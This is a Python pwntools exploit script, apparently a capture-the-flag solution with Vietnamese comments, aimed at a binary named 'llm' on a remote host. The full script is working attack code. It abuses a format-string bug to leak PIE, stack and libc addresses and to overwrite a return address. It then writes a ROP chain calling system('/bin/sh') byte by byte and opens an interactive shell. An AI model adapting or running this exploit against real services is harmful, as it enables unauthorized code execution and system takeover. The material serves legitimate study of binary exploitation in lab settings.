from pwn import *

HOST = '10.42.77.10'
PORT = 1337

context.log_level = 'info'
REMOTE = True 

elf = context.binary = ELF('./llm')

if REMOTE:
    p = remote(HOST, PORT)
else:
    p = process('./llm')

# =========================================================
# GIAI ĐOẠN 1: LEAK PIE, STACK VÀ TẠO LOOP
# =========================================================
p.recvuntil(b"Please provide your input\n")
p.send(b"%11$p|%13$p|%10$p")

raw_leak = p.recvuntil(b"Field:\n")
leak_data = raw_leak.split(b"|")

pie_leak = int(leak_data[0], 16)
stack_leak = int(leak_data[2].replace(b"Field:\n", b"").strip(), 16)

elf.address = pie_leak - 0x121e
echo_ret_addr = stack_leak - 8
main_lsb = (elf.sym['main'] + 4) & 0xffff 

log.success(f"[+] PIE Base: {hex(elf.address)}")
log.success(f"[+] Stack Target: {hex(stack_leak)}")
log.success(f"[+] Echo Ret Addr: {hex(echo_ret_addr)}")

p.recvuntil(b"Please provide your input\n")
p.send(f"%{main_lsb}c%8$hn".encode().ljust(16, b'A') + p64(echo_ret_addr))

# =========================================================
# GIAI ĐOẠN 2: LEAK ĐỊA CHỈ HÀM PUTS
# =========================================================
p.recvuntil(b"Please provide your input\n")
payload_got = b"%7$sAAAA" + p64(elf.got['puts'])
p.send(payload_got)

raw_puts = p.recvuntil(b"AAAA")
puts_leak = u64(raw_puts[:-4].ljust(8, b'\x00'))
log.success(f"[+] SERVER PUTS LEAK: {hex(puts_leak)}")

# Vòng lại Main
p.recvuntil(b"Field:\n")
p.recvuntil(b"Please provide your input\n")
p.send(f"%{main_lsb}c%8$hn".encode().ljust(16, b'A') + p64(echo_ret_addr))

# =========================================================
# GIAI ĐOẠN 2.5: LEAK THÊM HÀM READ ĐỂ CHỐT LIBC
# =========================================================
p.recvuntil(b"Please provide your input\n")
payload_got_read = b"%7$sAAAA" + p64(elf.got['read'])
p.send(payload_got_read)

raw_read = p.recvuntil(b"AAAA")
read_leak = u64(raw_read[:-4].ljust(8, b'\x00'))
log.success(f"[+] SERVER READ LEAK: {hex(read_leak)}")

# Vòng lại Main để chuẩn bị nhồi ROP
p.recvuntil(b"Field:\n")
p.recvuntil(b"Please provide your input\n")
p.send(f"%{main_lsb}c%8$hn".encode().ljust(16, b'A') + p64(echo_ret_addr))

# =========================================================
# GIAI ĐOẠN 3: XÂY DỰNG ROP CHAIN BẰNG BYTE-BY-BYTE
# =========================================================
libc = ELF('./libc6_2.41.so') 
libc.address = puts_leak - libc.sym['puts']
log.success(f"[+] Libc Base (Server): {hex(libc.address)}")

rop = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
bin_sh = next(libc.search(b'/bin/sh'))
system_addr = libc.sym['system']

log.info("Đang nạp đạn ROP Chain (Byte-by-Byte)...")

def write_addr(target_addr, addr_val, num_bytes=6):
    log.info(f"  -> Ghi {hex(addr_val)} vào {hex(target_addr)}")
    for i in range(num_bytes):
        byte_val = (addr_val >> (i * 8)) & 0xff
        if byte_val == 0:
            payload = f"%8$hhn".encode().ljust(16, b'A') + p64(target_addr + i)
        else:
            payload = f"%{byte_val}c%8$hhn".encode().ljust(16, b'A') + p64(target_addr + i)
        
        p.recvuntil(b"Please provide your input\n")
        p.send(payload)
        p.recvuntil(b"Please provide your input\n")
        p.send(f"%{main_lsb}c%8$hn".encode().ljust(16, b'A') + p64(echo_ret_addr))

# Ghi ROP Chain ngay dưới chân hàm echo (tại stack_leak)
write_addr(stack_leak, pop_rdi, 6)             
write_addr(stack_leak + 8, bin_sh, 6)  
write_addr(stack_leak + 16, system_addr, 6)       

# =========================================================
# GIAI ĐOẠN 4: KÍCH NỔ SHELL BẰNG STACK PIVOT
# =========================================================
# Lấy một lệnh 'ret' có sẵn trong file llm (main + 110)
pie_ret_lsb = (elf.sym['main'] + 110) & 0xffff

# Mục Name: Gửi bừa chữ X
p.recvuntil(b"Please provide your input\n")
p.send(b"X") 

# Mục Field: Ghi lệnh 'ret' đè lên echo_ret_addr
p.recvuntil(b"Please provide your input\n")
payload_break_loop = f"%{pie_ret_lsb}c%8$hn".encode().ljust(16, b'A') + p64(echo_ret_addr)
p.send(payload_break_loop)

p.interactive()